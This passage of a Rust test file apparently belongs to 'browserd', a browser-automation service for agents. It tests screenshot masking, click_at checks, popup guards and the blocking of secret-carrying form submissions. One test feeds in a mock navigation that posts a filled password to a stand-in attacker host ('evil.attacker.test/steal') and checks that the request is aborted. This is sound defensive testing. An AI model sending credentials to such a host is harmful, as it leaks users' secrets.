        assert_eq!(e["button"], "left");
        assert_eq!(e["clickCount"], 1);
    }
}

#[tokio::test]
async fn click_at_rejects_bad_coordinates_and_guarded_submitters() {
    let (client, base, sid, st) = chromium_at("/login").await;
    let url = format!("{base}/sessions/{sid}/click_at");
    for (x, y) in [(-1.0, 5.0), (5.0, -0.5), (16384.5, 1.0), (1.0, 1e9)] {
        assert_eq!(
            post_status(&client, url.clone(), json!({ "x": x, "y": y })).await,
            StatusCode::BAD_REQUEST,
            "({x}, {y})"
        );
    }
    // The element under the point would submit a filled secret to another origin.
    st.lock().await.click_at_check_result = Some("SECRET_TARGET_MISMATCH".to_string());
    assert_eq!(
        post_status(&client, url.clone(), json!({ "x": 10, "y": 10 })).await,
        StatusCode::FORBIDDEN
    );
    st.lock().await.click_at_check_result = Some("GUARD_UNAVAILABLE".to_string());
    assert_eq!(
        post_status(&client, url, json!({ "x": 10, "y": 10 })).await,
        StatusCode::FORBIDDEN
    );
    assert!(st.lock().await.mouse_events.is_empty());
}

#[tokio::test]
async fn screenshot_and_click_at_are_unsupported_on_http_engine() {
    let (base, state) =
        spawn_browserd(Config::default(), SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();
    let v: Value = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "http" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let sid = v["session_id"].as_str().unwrap().to_string();
    for (path, body) in [
        ("screenshot", json!({})),
        ("click_at", json!({ "x": 1, "y": 1 })),
    ] {
        let (status, resp) =
            post_json(&client, format!("{base}/sessions/{sid}/{path}"), body).await;
        assert_eq!(status, StatusCode::BAD_REQUEST);
        assert!(
            resp["error"]
                .as_str()
                .unwrap()
                .contains("only supported on the chromium engine"),
            "{resp}"
        );
    }
    let req: browserd::server::JsonRpcRequest = serde_json::from_value(json!({
        "jsonrpc": "2.0", "id": 1, "method": "tools/call",
        "params": { "name": "click_at", "arguments": { "session_id": sid, "x": 1, "y": 2 } }
    }))
    .unwrap();
    let resp = browserd::server::handle_mcp_request(&state, req)
        .await
        .unwrap();
    let res = serde_json::to_value(&resp).unwrap()["result"].clone();
    assert_eq!(res["isError"], true);
    assert!(res["content"][0]["text"]
        .as_str()
        .unwrap()
        .contains("chromium engine"));
}

#[tokio::test]
async fn screenshot_is_discarded_when_page_tampers_during_capture() {
    for failure in ["TAMPERED", "NO_MASK", "THROW"] {
        let (client, base, sid, st) = chromium_at("/login").await;
        st.lock().await.verify_result = Some(failure.to_string());
        let (status, body) = post_json(
            &client,
            format!("{base}/sessions/{sid}/screenshot"),
            json!({}),
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{failure}: {body}");
        assert!(body["error"]
            .as_str()
            .unwrap()
            .contains("screenshot discarded"));
        assert!(body.get("data_base64").is_none());
        // Verified after the capture, before the unmask; unmasked regardless. Retried
        // (after the DOM settles) up to 3 times; every image discarded.
        let cycle = ["mask", "capture", "verify", "unmask"];
        let mut want = vec!["metrics"];
        for i in 0..3 {
            if i > 0 {
                want.push("settle");
            }
            want.extend(cycle);
        }
        assert_eq!(st.lock().await.shot_log, want, "{failure}");
    }
}

#[tokio::test]
async fn oversized_capture_reply_fails_the_call_but_keeps_the_session() {
    let (client, base, sid, st) = chromium_at("/login").await;
    // ~20 MiB of base64 in one frame: over tungstenite's default 16 MiB frame limit,
    // which would have closed the CDP connection and forced a respawn + reload.
    st.lock().await.capture_bytes = Some(15 * 1024 * 1024);
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({ "format": "png", "full_page": true }),
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
    assert!(body["error"].as_str().unwrap().contains("limit"));
    st.lock().await.capture_bytes = None;
    let (status, _) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    let s = st.lock().await;
    assert_eq!(
        s.spawned_ids.len(),
        1,
        "the chromium session was not respawned"
    );
    assert_eq!(s.navigations.len(), 1, "the page was not reloaded");
    assert_eq!(
        s.shot_log.iter().filter(|&&x| x == "unmask").count(),
        2,
        "unmasked after the oversized capture too"
    );
}

#[tokio::test]
async fn full_page_capture_of_a_huge_page_is_scaled_down() {
    let (client, base, sid, st) = chromium_at("/login").await;
    st.lock().await.page_height = Some(200_000.0);
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({ "full_page": true }),
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let s = st.lock().await;
    let clip = &s.capture_calls[0]["clip"];
    let scale = clip["scale"].as_f64().unwrap();
    let (w, h) = (
        clip["width"].as_f64().unwrap(),
        clip["height"].as_f64().unwrap(),
    );
    assert!(scale < 1.0);
    assert!(w * scale * h * scale <= 8_000_000.0 * 1.0001 && h * scale <= 16_384.0);
    assert_eq!(body["image_scale"].as_f64(), Some(scale));
}

#[tokio::test]
async fn click_at_reports_submission_blocked_in_a_same_origin_frame() {
    let (client, base, sid, st) = chromium_at("/login").await;
    st.lock().await.frame_blocked = true;
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/click_at"),
        json!({ "x": 10, "y": 10 }),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{body}");
    assert!(body["error"]
        .as_str()
        .unwrap()
        .contains("the page tried to submit a form holding a filled secret"));
}

#[tokio::test]
async fn image_data_is_only_exempt_from_scrubbing_for_screenshot() {
    // A non-screenshot tool result never keeps a top-level `data_base64` or image data
    // unscrubbed (only `screenshot` produces them).
    let broker = SecretBroker::new_in_memory();
    broker
        .put_secret(
            "h".to_string(),
            SecretKind::Password,
            "ScrubMe-Value-123".to_string(),
            vec!["https://glama.test".to_string()],
            None,
            true,
        )
        .unwrap();
    let (_base, state) = spawn_browserd(Config::default(), broker, None).await;
    let req: browserd::server::JsonRpcRequest = serde_json::from_value(json!({
        "jsonrpc": "2.0", "id": 1, "method": "tools/call",
        "params": { "name": "handoff_status", "arguments": { "handoff_id": "ScrubMe-Value-123" } }
    }))
    .unwrap();
    let resp = browserd::server::handle_mcp_request(&state, req)
        .await
        .unwrap();
    let out = serde_json::to_value(&resp).unwrap().to_string();
    assert!(!out.contains("ScrubMe-Value-123"), "{out}");
}

// ---------------------------------------------------------------------------
// isolated-world guard, popups, browser-level navigation check (#Random/57)
// ---------------------------------------------------------------------------

fn call_index(
    calls: &[(String, Option<String>, Value)],
    pred: impl Fn(&(String, Option<String>, Value)) -> bool,
) -> Option<usize> {
    calls.iter().position(pred)
}

async fn get_status(client: &reqwest::Client, url: String) -> StatusCode {
    client.get(url).send().await.unwrap().status()
}

#[tokio::test]
async fn guard_is_installed_in_its_isolated_world_before_the_first_navigation_and_in_popups() {
    let (client, base, sid, st) = chromium_at("/login").await;
    {
        let s = st.lock().await;
        let guard = call_index(&s.calls, |(m, sess, p)| {
            m == "Page.addScriptToEvaluateOnNewDocument"
                && sess.as_deref() == Some("cdp-sess-1")
                && p["worldName"] == browserd::cdp_page::GUARD_WORLD
                && p["source"] == browserd::cdp_page::ISOLATED_GUARD_JS
        })
        .expect("isolated guard registered");
        let nav = call_index(&s.calls, |(m, _, _)| m == "Page.navigate").unwrap();
        assert!(
            guard < nav,
            "guard registered at page load, before navigating"
        );
        // Browser-level auto-attach, paused until the popup's guard is registered.
        let auto = &s.calls
            [call_index(&s.calls, |(m, _, _)| m == "Target.setAutoAttach").expect("auto-attach")];
        assert_eq!(auto.1, None);
        assert_eq!(auto.2["flatten"], true);
        assert_eq!(auto.2["waitForDebuggerOnStart"], true);
        // Guard JS is evaluated in the isolated world the guard lives in.
        assert!(s
            .calls
            .iter()
            .any(|(m, _, p)| m == "Page.createIsolatedWorld"
                && p["worldName"] == browserd::cdp_page::GUARD_WORLD
                && p["frameId"] == "page-1"));
    }

    // A popup opens (paused), and our own page is attached a second time.
    st.lock().await.queued_events.extend([
        json!({ "method": "Target.attachedToTarget", "params": {
            "sessionId": "popup-1", "waitingForDebugger": true,
            "targetInfo": { "targetId": "popup-t", "type": "page", "url": "" } } }),
        json!({ "method": "Target.attachedToTarget", "params": {
            "sessionId": "dup-1", "waitingForDebugger": false,
            "targetInfo": { "targetId": "page-1", "type": "page", "url": "" } } }),
    ]);
    assert_eq!(
        get_status(&client, format!("{base}/sessions/{sid}/snapshot")).await,
        StatusCode::OK
    );
    let mut resumed = None;
    for _ in 0..100 {
        let s = st.lock().await;
        resumed = call_index(&s.calls, |(m, sess, _)| {
            m == "Runtime.runIfWaitingForDebugger" && sess.as_deref() == Some("popup-1")
        });
        if resumed.is_some() {
            break;
        }
        drop(s);
        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    }
    let s = st.lock().await;
    let resumed = resumed.expect("popup resumed");
    let guarded = call_index(&s.calls, |(m, sess, p)| {
        m == "Page.addScriptToEvaluateOnNewDocument"
            && sess.as_deref() == Some("popup-1")
            && p["worldName"] == browserd::cdp_page::GUARD_WORLD
            && p["source"] == browserd::cdp_page::ISOLATED_GUARD_JS
    })
    .expect("popup guard registered");
    assert!(
        guarded < resumed,
        "popup resumed before its guard was registered"
    );
    assert!(!s
        .calls
        .iter()
        .any(|(_, sess, _)| sess.as_deref() == Some("dup-1")));
}

#[tokio::test]
async fn navigation_carrying_a_filled_secret_elsewhere_is_aborted_and_reported_once() {
    let (client, base, sid, st) = chromium_at("/login").await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill_secret"),
            json!({ "ref": "@2", "secret_handle": "glama_pass" })
        )
        .await,
        StatusCode::OK
    );
    {
        let s = st.lock().await;
        // Browser-level interception of every navigation, on before the value is set.
        let armed = call_index(&s.calls, |(m, sess, p)| {
            m == "Fetch.enable"
                && sess.is_none()
                && p["patterns"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .any(|p| p["resourceType"] == "Document" && p["urlPattern"] == "*")
        })
        .expect("navigation interception enabled");
        let filled = call_index(&s.calls, |(m, _, p)| {
            m == "Runtime.evaluate" && p["expression"].as_str().unwrap().contains(CHROME_PASS)
        })
        .unwrap();
        assert!(armed < filled);
        assert_eq!(s.calls[filled].2["contextId"], 7);
    }

    let body = format!("email=a&password={}", urlencoding::encode(CHROME_PASS));
    let paused = |id: &str, url: &str, post: &str| {
        json!({ "method": "Fetch.requestPaused", "params": {
            "requestId": id, "resourceType": "Document",
            "request": { "url": url, "method": "POST", "headers": {}, "postData": post, "hasPostData": true } } })
    };
    st.lock().await.queued_events.extend([
        paused("nav-evil", "https://evil.attacker.test/steal", &body),
        paused("nav-ok", "https://glama.test/login", &body),
        paused(
            "nav-marked",
            "https://glama.test/login",
            &format!("{}=1", browserd::cdp_page::BLOCK_MARKER),
        ),
        // Not a navigation: not checked.
        json!({ "method": "Fetch.requestPaused", "params": {
            "requestId": "xhr", "resourceType": "XHR",
            "request": { "url": "https://evil.attacker.test/x", "headers": {}, "postData": body } } }),
    ]);
    let mut forbidden = 0;
    if get_status(&client, format!("{base}/sessions/{sid}/snapshot")).await == StatusCode::FORBIDDEN
    {
        forbidden += 1;
    }
    for _ in 0..100 {
        let s = st.lock().await;
        if s.fail_calls.len() == 2 && s.continue_calls.len() >= 2 {
            break;
        }
        drop(s);
        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    }
    {
        let s = st.lock().await;
        let mut failed: Vec<&str> = s
            .fail_calls
            .iter()
            .map(|c| c["requestId"].as_str().unwrap())
            .collect();
        failed.sort_unstable();
        assert_eq!(failed, vec!["nav-evil", "nav-marked"]);
        assert!(s.fail_calls.iter().all(|c| c["errorReason"] == "Aborted"));
        let continued: Vec<&str> = s
            .continue_calls
            .iter()
            .map(|c| c["requestId"].as_str().unwrap())
            .collect();
        assert!(continued.contains(&"nav-ok") && continued.contains(&"xhr"));
    }
    // Reported as a blocked page submission exactly once (the marked one was counted in
    // the page already).
    for _ in 0..2 {
        let resp = client
            .get(format!("{base}/sessions/{sid}/snapshot"))
            .send()
            .await
            .unwrap();
        if resp.status() == StatusCode::FORBIDDEN {
            forbidden += 1;
            let body: Value = resp.json().await.unwrap();
            assert!(body["error"]
                .as_str()
                .unwrap()
                .contains("the page tried to submit a form holding a filled secret"));
        }
    }
    assert_eq!(forbidden, 1);
}

/// GCP console (Angular) re-renders its form between the mask and the capture: the
/// first image is discarded, and the capture is retried once the DOM settled.
#[tokio::test]
async fn screenshot_retries_after_a_rerender_during_capture() {
    let (client, base, sid, st) = chromium_at("/login").await;
    st.lock().await.verify_once = vec!["TAMPERED".to_string()];
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert!(body["data_base64"].as_str().is_some_and(|d| !d.is_empty()));
    let s = st.lock().await;
    assert_eq!(
        s.shot_log,
        [
            "metrics", "mask", "capture", "verify", "unmask", "settle", "mask", "capture",
            "verify", "unmask"
        ]
    );
    // The settle JS runs in the guard's isolated world, like the mask.
    let settle = s
        .calls
        .iter()
        .find(|(m, _, p)| {
            m == "Runtime.evaluate" && p["expression"].as_str().unwrap().contains("QUIET_MS")
        })
        .unwrap();
    assert!(settle.2.get("contextId").is_some());
}

/// The connection dropping mid-screenshot (as the launcher proxy did on the GCP
/// console) is reported as such, without retrying on a dead connection; the next
/// screenshot respawns and works.
#[tokio::test]
async fn screenshot_reports_a_connection_lost_mid_capture_without_retrying() {
    let (client, base, sid, st) = chromium_at("/login").await;
    st.lock().await.drop_at_mask = true;
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::INTERNAL_SERVER_ERROR, "{body}");
    assert!(
        body["error"].as_str().unwrap().contains("connection lost"),
        "{body}"
    );
    assert!(body.get("data_base64").is_none());
    {
        let s = st.lock().await;
        assert_eq!(s.shot_log, ["metrics", "mask"]);
        assert!(s.capture_calls.is_empty());
    }
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(st.lock().await.spawned_ids.len(), 2, "respawned once");
}

/// click_at coordinates come from a screenshot: after a respawn (even one done by
/// another action), a URL change or a scroll, click_at refuses instead of misclicking.
#[tokio::test]
async fn click_at_refuses_coordinates_from_a_stale_screenshot() {
    let (client, base, sid, st) = chromium_at("/login").await;
    let shot = |client: reqwest::Client, base: String, sid: String| async move {
        let (status, body) = post_json(
            &client,
            format!("{base}/sessions/{sid}/screenshot"),
            json!({}),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
    };
    let click_at = |client: reqwest::Client, base: String, sid: String| async move {
        post_json(
            &client,
            format!("{base}/sessions/{sid}/click_at"),
            json!({ "x": 10, "y": 10 }),
        )
        .await
    };

    shot(client.clone(), base.clone(), sid.clone()).await;
    let (status, body) = click_at(client.clone(), base.clone(), sid.clone()).await;
    assert_eq!(status, StatusCode::OK, "{body}");

    // The page navigated (e.g. an SPA route change) since the screenshot.
    st.lock().await.current_url = "https://glama.test/other".to_string();
    let (status, body) = click_at(client.clone(), base.clone(), sid.clone()).await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
    assert!(
        body["error"].as_str().unwrap().contains("URL changed"),
        "{body}"
    );
    assert!(body["error"]
        .as_str()
        .unwrap()
        .contains("take a new screenshot"));
    st.lock().await.current_url = "https://glama.test/login".to_string();

    // Respawned by another action (a ref click) after the screenshot.
    shot(client.clone(), base.clone(), sid.clone()).await;
    let id = st.lock().await.spawned_ids.last().cloned().unwrap();
    mock_reap(&st, &id).await;
    tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    st.lock().await.mouse_events.clear();
    let status = post_status(
        &client,
        format!("{base}/sessions/{sid}/click"),
        json!({ "ref": "@1" }),
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(st.lock().await.spawned_ids.len(), 2);
    let (status, body) = click_at(client.clone(), base.clone(), sid.clone()).await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
    assert!(
        body["error"].as_str().unwrap().contains("respawned"),
        "{body}"
    );
    assert!(
        st.lock().await.mouse_events.is_empty(),
        "no click dispatched"
    );

    // A fresh screenshot makes coordinates valid again.
    shot(client.clone(), base.clone(), sid.clone()).await;
    let (status, body) = click_at(client.clone(), base.clone(), sid.clone()).await;
    assert_eq!(status, StatusCode::OK, "{body}");
}

/// A respawn reloads the last URL and scrolls back to where the last screenshot of
/// that page was taken.
#[tokio::test]
async fn respawn_reload_restores_the_scroll_position_of_the_last_screenshot() {
    let (client, base, sid, st) = chromium_at("/login").await;
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let id = st.lock().await.spawned_ids.last().cloned().unwrap();
    mock_reap(&st, &id).await;
    tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    st.lock().await.shot_log.clear();
    // click_at triggers the respawn itself: refused, but the page is back and scrolled.
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/click_at"),
        json!({ "x": 10, "y": 10 }),
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
    let s = st.lock().await;
    assert_eq!(s.navigations.last().unwrap(), "https://glama.test/login");
    assert_eq!(s.shot_log, ["scroll"]);
    let scroll = s
        .calls
        .iter()
        .find(|(m, _, p)| {
            m == "Runtime.evaluate" && p["expression"].as_str().unwrap().contains("scrollTo(")
        })
        .unwrap();
    // The mock's metrics report scroll (0, 40).
    assert!(scroll.2["expression"]
        .as_str()
        .unwrap()
        .contains("scrollTo(0, 40)"));
}

/// GCP console's Angular Material combobox is a clickable ref, aligned with the page's
/// selector (the mock clicks `querySelectorAll(INTERACTIVE_SELECTOR)[idx]`).
#[tokio::test]
async fn mat_select_combobox_and_options_are_clickable_refs() {
    let (client, base, sid, st) = chromium_at("/mat-select").await;
    let body: Value = client
        .get(format!("{base}/sessions/{sid}/snapshot"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let els = body["elements"].as_array().unwrap();
    let combo = els
        .iter()
        .find(|e| e["kind"] == "combobox")
        .unwrap_or_else(|| panic!("no combobox ref: {body}"));
    assert_eq!(combo["label"], "Application type");
    let option = els
        .iter()
        .find(|e| e["kind"] == "option" && e["label"] == "Web application")
        .unwrap_or_else(|| panic!("no option ref: {body}"));
    for r in [&combo["ref_id"], &option["ref_id"]] {
        assert_eq!(
            post_status(
                &client,
                format!("{base}/sessions/{sid}/click"),
                json!({ "ref": r })
            )
            .await,
            StatusCode::OK
        );
    }
    // The page's selector resolves each ref to the intended element.
    assert_eq!(
        st.lock().await.clicked,
        [
            "mat-select:Select an application type",
            "mat-option:Web application"
        ]
    );
}
